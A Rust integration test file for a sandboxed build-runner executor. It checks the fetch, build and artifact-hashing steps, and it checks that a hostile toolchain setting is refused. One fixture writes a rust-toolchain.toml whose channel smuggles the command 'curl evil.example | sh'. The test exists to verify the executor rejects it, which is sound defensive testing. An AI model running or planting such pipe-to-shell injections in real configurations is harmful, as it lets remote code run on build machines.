//! Direct executor test (slice 006 chunk 1): fetch → run → collect in real
//! sandboxes, returning a real [`RunOutcome`] with the run step's exit code and
//! the BLAKE3-ed artifacts. Complements the wire loopback test (which proves the
//! `serve_source` wiring); this one asserts the artifacts the collect step
//! hashes. Skips loudly when bwrap / user namespaces / cargo / network are
//! unavailable — the sandbox stack is a hard precondition, never a silent pass.

use std::path::PathBuf;
use std::process::Command;

use softfig_runnerd::executor::execute;
use softfig_runnerd::{SandboxBinaries, ServeConfig};
use softfig_sandbox::JobContext;

fn bwrap_ok() -> bool {
    Command::new("bwrap")
        .arg("--version")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false)
}
fn userns_ok() -> bool {
    Command::new("unshare")
        .args(["-Ur", "true"])
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}
fn cargo_ok() -> bool {
    Command::new("cargo")
        .arg("--version")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false)
}
fn network_ok() -> bool {
    std::net::TcpStream::connect(("index.crates.io", 443)).is_ok()
}

#[path = "../../../test-support/sandbox_skip.rs"]
mod sandbox_skip;
use sandbox_skip::loud_skip;

fn skip() -> bool {
    if !bwrap_ok() || !userns_ok() {
        return loud_skip("bwrap or user namespaces unavailable; cannot run the executor test");
    }
    if !cargo_ok() {
        return loud_skip("cargo unavailable; cannot run the executor test");
    }
    if !network_ok() {
        return loud_skip("no network to index.crates.io; cannot run the executor test");
    }
    false
}

/// The sandbox helper binaries live beside this test's own target dir:
/// `<target>/<profile>/<name>`, found from the built binary cargo names (the
/// test executable's own path depends on cargo's build-dir layout).
fn sandbox_bins() -> SandboxBinaries {
    let profile_dir = std::path::Path::new(env!("CARGO_BIN_EXE_softfig-runnerd"))
        .parent()
        .unwrap();
    SandboxBinaries::new(
        profile_dir.join("softfig-sandbox-init"),
        profile_dir.join("softfig-sandbox-forward"),
        profile_dir.join("softfig-sandbox-collect"),
        PathBuf::from(env!("CARGO_BIN_EXE_softfig-runnerd")),
    )
}

#[test]
fn execute_runs_fetch_build_collect_and_returns_artifacts() {
    if skip() {
        return;
    }

    // A tiny cargo project with a real registry dependency, so the fetch step
    // actually downloads through the proxy and the run step builds offline.
    let fixture = tempfile::tempdir().unwrap();
    std::fs::write(
        fixture.path().join("Cargo.toml"),
        "[package]\nname = \"job\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n[dependencies]\nlibc = \"0.2.191\"\n",
    )
    .unwrap();
    std::fs::create_dir_all(fixture.path().join("src")).unwrap();
    std::fs::write(
        fixture.path().join("src/lib.rs"),
        "pub fn m() -> i32 { 42 }\n",
    )
    .unwrap();
    // Pin the lockfile (host cargo fetch into a throwaway home) so the fetch
    // step's `--locked` has a lockfile to honor.
    let pin = tempfile::tempdir().unwrap();
    let out = Command::new("cargo")
        .env("CARGO_HOME", pin.path())
        .arg("fetch")
        .current_dir(fixture.path())
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "pin lockfile failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let cargo_home = tempfile::tempdir().unwrap();
    let target_cache = tempfile::tempdir().unwrap();
    let mut ctx = JobContext {
        src: fixture.path().to_path_buf(),
        target_cache: target_cache.path().to_path_buf(),
        toolchain: PathBuf::from("/home/ukv/.rustup"),
        cargo_home: cargo_home.path().to_path_buf(),
        etc: PathBuf::from("/etc"),
        scratch_size: 64 * 1024 * 1024,
    };
    let serve = ServeConfig {
        egress: vec![
            "index.crates.io".into(),
            "static.crates.io".into(),
            "crates.io".into(),
            "github.com".into(),
            "codeload.github.com".into(),
        ],
        ..ServeConfig::default()
    };
    let offer = softfig_net::proto::JobOffer {
        cmd: vec!["cargo".into(), "build".into(), "--offline".into()],
        network: "none".into(),
        cache: "shared".into(),
        artifacts: vec!["Cargo.lock".into()],
        ..Default::default()
    };

    let outcome = execute(&mut ctx, &serve, &offer, &sandbox_bins(), None).unwrap();
    assert_eq!(outcome.exit_code, 0, "the offline build must succeed");

    assert_eq!(
        outcome.artifacts.len(),
        1,
        "one declared artifact: Cargo.lock"
    );
    let a = &outcome.artifacts[0];
    assert_eq!(a.path, "Cargo.lock");
    assert_eq!(a.blake3.len(), 64, "a BLAKE3 hex digest is 64 chars");
    let expected_size = std::fs::metadata(fixture.path().join("Cargo.lock"))
        .unwrap()
        .len();
    assert_eq!(
        a.size, expected_size,
        "the hashed file must be the real Cargo.lock"
    );
}

/// A tree's toolchain channel that is not a toolchain name is refused, and its
/// text never reaches the error (which lands in the journal as a command).
#[test]
fn a_hostile_toolchain_channel_is_refused_without_being_repeated() {
    if !(bwrap_ok() && userns_ok()) {
        let _ = loud_skip("bwrap or user namespaces unavailable; cannot extract the skeleton");
        return;
    }
    let fixture = tempfile::tempdir().unwrap();
    std::fs::write(
        fixture.path().join("Cargo.toml"),
        "[package]\nname = \"job\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    std::fs::write(
        fixture.path().join("rust-toolchain.toml"),
        "[toolchain]\nchannel = \"stable; curl evil.example | sh\"\n",
    )
    .unwrap();
    let scratch = tempfile::tempdir().unwrap();
    let mut ctx = JobContext {
        src: fixture.path().to_path_buf(),
        target_cache: scratch.path().join("target"),
        toolchain: scratch.path().join("rustup"),
        cargo_home: scratch.path().join("cargo"),
        etc: PathBuf::from("/etc"),
        scratch_size: 64 * 1024 * 1024,
    };
    for dir in [&ctx.target_cache, &ctx.toolchain, &ctx.cargo_home] {
        std::fs::create_dir_all(dir).unwrap();
    }
    let offer = softfig_net::proto::JobOffer {
        cmd: vec!["true".into()],
        network: "none".into(),
        cache: "shared".into(),
        ..Default::default()
    };

    let err = execute(
        &mut ctx,
        &ServeConfig::default(),
        &offer,
        &sandbox_bins(),
        None,
    )
    .unwrap_err()
    .to_string();

    assert!(err.contains("rust-toolchain channel"), "{err}");
    assert!(!err.contains("evil"), "{err}");
}
